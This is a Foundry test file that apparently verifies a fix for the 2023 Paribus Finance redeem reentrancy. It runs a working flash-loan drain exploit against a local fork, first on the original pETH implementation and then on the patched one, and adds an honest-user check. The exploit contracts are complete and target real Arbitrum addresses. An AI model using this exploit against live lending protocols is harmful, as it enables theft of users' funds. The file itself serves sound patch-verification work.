// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Paribus Finance (Arbitrum, April 2023) redeemFresh() reentrancy.
//
// The fix (patch/fix.diff): PToken.redeemFresh() writes totalSupply and
// accountTokens[redeemer] BEFORE doTransferOut() instead of after it. This is Paribus's own
// commit 4b1b7c5 ("Fix reentrancy issue", Paribus/paribus-protocol-contracts, 16 May 2023),
// applied to the verified pETH implementation PEtherDelegate 0x5b0ec4…a8e7, the code the pETH
// proxy 0x375Ae7…3198 delegatecalls. The patched runtime in patch/runtime/<address>.hex is the
// patched verified source compiled with the on-chain settings (solc 0.5.17, optimizer 200 runs);
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// The attack below is the EVM Playground's exploit contract for this page
// (ParibusReentrancyDrain + ParibusReentrancyExploiter), a self-contained copy of
// test/Paribus_exp.sol's inline attack without the final Curve USDT/WBTC -> WETH swaps (the
// Curve pool's math helper is not in anvil_state.json), so the same contract runs against both
// versions of the pETH implementation.
//
// Run offline: _shared/run_poc.sh 2023-04-Paribus_exp --match-path test/Paribus_patch.sol -vv

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH9 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function withdraw(uint256 wad) external;
    function deposit() external payable;
}

interface ICErc20Delegate {
    function mint(uint256 mintAmount) external returns (uint256);
    function redeem(uint256 redeemTokens) external returns (uint256);
    function borrow(uint256 borrowAmount) external returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getCash() external view returns (uint256);
    function exchangeRateStored() external view returns (uint256);
}

interface IUnitroller {
    function enterMarkets(address[] memory cTokens) external returns (uint256[] memory);
}

interface IAaveFlashloan {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

// ---- the Playground's exploit (scripts/poc-configs/synthetic/Paribus2023Reentrancy.sol) ----
contract ParibusReentrancyExploiter {
    IWETH9 constant WETH = IWETH9(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    ICErc20Delegate constant pETH = ICErc20Delegate(0x375Ae76F0450293e50876D0e5bDC3022CAb23198);

    function mint() external payable {
        WETH.withdraw(WETH.balanceOf(address(this)));
        payable(address(pETH)).call{value: address(this).balance}("");
    }

    function redeem() external payable {
        pETH.redeem(pETH.balanceOf(address(this)));
        payable(address(WETH)).call{value: address(this).balance}("");
        WETH.transfer(msg.sender, WETH.balanceOf(address(this)));
    }

    receive() external payable {}
}

contract ParibusReentrancyDrain {
    IERC20 constant WBTC = IERC20(0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f);
    IWETH9 constant WETH = IWETH9(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    IERC20 constant USDT = IERC20(0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9);
    ICErc20Delegate constant pUSDT = ICErc20Delegate(0xD3e323a672F6568390f29f083259debB44C41f41);
    ICErc20Delegate constant pWBTC = ICErc20Delegate(0x367351F854506DA9B230CbB5E47332b8E58A1863);
    ICErc20Delegate constant pETH = ICErc20Delegate(0x375Ae76F0450293e50876D0e5bDC3022CAb23198);
    IAaveFlashloan constant aaveV3 = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
    IUnitroller constant unitroller = IUnitroller(0x2130C88fd0891EA79430Fb490598a5d06bF2A545);

    ParibusReentrancyExploiter public exploiter;
    uint256 public nonce;

    function run() external {
        address[] memory assets = new address[](2);
        assets[0] = address(WETH);
        assets[1] = address(USDT);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 200 * 1e18;
        amounts[1] = 30_000 * 1e6;
        uint256[] memory modes = new uint256[](2);
        modes[0] = 0;
        modes[1] = 0;
        aaveV3.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata,
        uint256[] calldata,
        address,
        bytes calldata
    ) external payable returns (bool) {
        USDT.approve(address(aaveV3), type(uint256).max);
        WETH.approve(address(aaveV3), type(uint256).max);
        USDT.approve(address(pUSDT), type(uint256).max);
        WBTC.approve(address(pWBTC), type(uint256).max);

        exploiter = new ParibusReentrancyExploiter();
        WETH.transfer(address(exploiter), 100 * 1e18);
        exploiter.mint();

        WETH.withdraw(WETH.balanceOf(address(this)));
        payable(address(pETH)).call{value: address(this).balance}("");

        pUSDT.mint(USDT.balanceOf(address(this)));

        address[] memory cTokens = new address[](2);
        cTokens[0] = address(pETH);
        cTokens[1] = address(pUSDT);
        unitroller.enterMarkets(cTokens);

        pETH.borrow(13_075_471_156_463_824_220);

        pETH.redeem(pETH.balanceOf(address(this))); // reentrancy entry point

        exploiter.redeem();
        payable(address(WETH)).call{value: address(this).balance}("");
        return true;
    }

    receive() external payable {
        if (nonce == 2) {
            pUSDT.borrow(USDT.balanceOf(address(pUSDT)));
            pWBTC.borrow(WBTC.balanceOf(address(pWBTC)));
        }
        nonce++;
    }
}

// ---- an honest pETH user (mints with ETH, redeems back) ----
contract HonestSupplier {
    ICErc20Delegate constant pETH = ICErc20Delegate(0x375Ae76F0450293e50876D0e5bDC3022CAb23198);

    function supply() external payable {
        (bool ok,) = payable(address(pETH)).call{value: msg.value}(""); // PEther's fallback mints
        require(ok, "mint failed");
    }

    function redeemAll() external returns (uint256 err) {
        err = pETH.redeem(pETH.balanceOf(address(this)));
    }

    receive() external payable {}
}

contract ParibusPatchTest is Test {
    // pETH implementation (PEtherDelegate) that the pETH proxy delegatecalls at the fork block
    address constant PETH_IMPL = 0x5B0ec471565E36E5A33C35b861dd752E16f3A8e7;
    bytes32 constant SALT = bytes32(uint256(0x9a21b05));
    string constant PATCHED_RUNTIME = "patch/runtime/0x5b0ec471565e36e5a33c35b861dd752e16f3a8e7.hex";

    IERC20 constant WBTC = IERC20(0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f);
    IERC20 constant USDT = IERC20(0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9);
    ICErc20Delegate constant pUSDT = ICErc20Delegate(0xD3e323a672F6568390f29f083259debB44C41f41);
    ICErc20Delegate constant pWBTC = ICErc20Delegate(0x367351F854506DA9B230CbB5E47332b8E58A1863);
    ICErc20Delegate constant pETH = ICErc20Delegate(0x375Ae76F0450293e50876D0e5bDC3022CAb23198);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 79_308_097);
        vm.label(PETH_IMPL, "PEtherDelegate");
        vm.label(address(pETH), "pETH");
        vm.label(address(pUSDT), "pUSDT");
        vm.label(address(pWBTC), "pWBTC");
        vm.label(address(USDT), "USDT");
        vm.label(address(WBTC), "WBTC");
    }

    function _applyPatch() internal {
        vm.etch(PETH_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original pETH implementation the reentrant borrows drain pUSDT and pWBTC.
    function test_vulnerable_exploitDrainsPUSDTAndPWBTC() public {
        uint256 usdtCash = USDT.balanceOf(address(pUSDT));
        uint256 wbtcCash = WBTC.balanceOf(address(pWBTC));
        ParibusReentrancyDrain exploit = new ParibusReentrancyDrain{salt: SALT}(); // CREATE2: the CREATE address is taken in the state
        exploit.run();

        emit log_named_decimal_uint("pUSDT cash before", usdtCash, 6);
        emit log_named_decimal_uint("pWBTC cash before", wbtcCash, 8);
        emit log_named_decimal_uint("exploit USDT profit", USDT.balanceOf(address(exploit)), 6);
        emit log_named_decimal_uint("exploit WBTC profit", WBTC.balanceOf(address(exploit)), 8);
        emit log_named_decimal_uint("exploit pETH left (collateral)", pETH.balanceOf(address(exploit)), 8);

        assertEq(USDT.balanceOf(address(pUSDT)), 0, "pUSDT cash drained");
        assertEq(WBTC.balanceOf(address(pWBTC)), 0, "pWBTC cash drained");
        assertEq(USDT.balanceOf(address(exploit)), 20_107_071_155, "20,107.071155 USDT kept after repaying Aave");
        assertEq(WBTC.balanceOf(address(exploit)), wbtcCash, "all pWBTC cash kept");
        assertEq(pETH.balanceOf(address(exploit)), 0, "the collateral behind the borrows was redeemed");
    }

    /// The same attack against the patched pETH implementation reverts; no market loses cash.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 usdtCash = USDT.balanceOf(address(pUSDT));
        uint256 wbtcCash = WBTC.balanceOf(address(pWBTC));
        uint256 ethCash = address(pETH).balance;
        ParibusReentrancyDrain exploit = new ParibusReentrancyDrain{salt: SALT}(); // CREATE2: the CREATE address is taken in the state

        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance")); // Aave cannot pull the 30,015 USDT back
        exploit.run();

        assertEq(USDT.balanceOf(address(pUSDT)), usdtCash, "pUSDT keeps its cash");
        assertEq(WBTC.balanceOf(address(pWBTC)), wbtcCash, "pWBTC keeps its cash");
        assertEq(address(pETH).balance, ethCash, "pETH keeps its cash");
        assertEq(USDT.balanceOf(address(exploit)), 0, "no USDT for the attacker");
        assertEq(WBTC.balanceOf(address(exploit)), 0, "no WBTC for the attacker");
        emit log_named_decimal_uint("pUSDT cash (unchanged)", USDT.balanceOf(address(pUSDT)), 6);
        emit log_named_decimal_uint("pWBTC cash (unchanged)", WBTC.balanceOf(address(pWBTC)), 8);
    }

    /// Honest flow on the patched implementation: supply ETH to pETH, redeem it all back.
    function test_patched_supplyAndRedeemEthStillWorks() public {
        _applyPatch();
        HonestSupplier user = new HonestSupplier{salt: SALT}();
        vm.deal(address(this), 10 ether);
        uint256 supplyBefore = pETH.totalSupply();

        user.supply{value: 10 ether}();
        uint256 minted = pETH.balanceOf(address(user));
        assertGt(minted, 0, "pETH minted");
        assertEq(pETH.totalSupply(), supplyBefore + minted, "totalSupply grows by the minted pETH");

        uint256 err = user.redeemAll();
        assertEq(err, 0, "redeem succeeds");
        assertEq(pETH.balanceOf(address(user)), 0, "pETH burned");
        assertEq(pETH.totalSupply(), supplyBefore, "totalSupply back to where it was");
        // the exchange rate only rounds down, so the user gets back 10 ETH less at most a few wei
        assertApproxEqAbs(address(user).balance, 10 ether, 1e9, "the 10 ETH comes back");
        emit log_named_decimal_uint("pETH minted for 10 ETH", minted, 8);
        emit log_named_decimal_uint("ETH redeemed", address(user).balance, 18);
    }
}
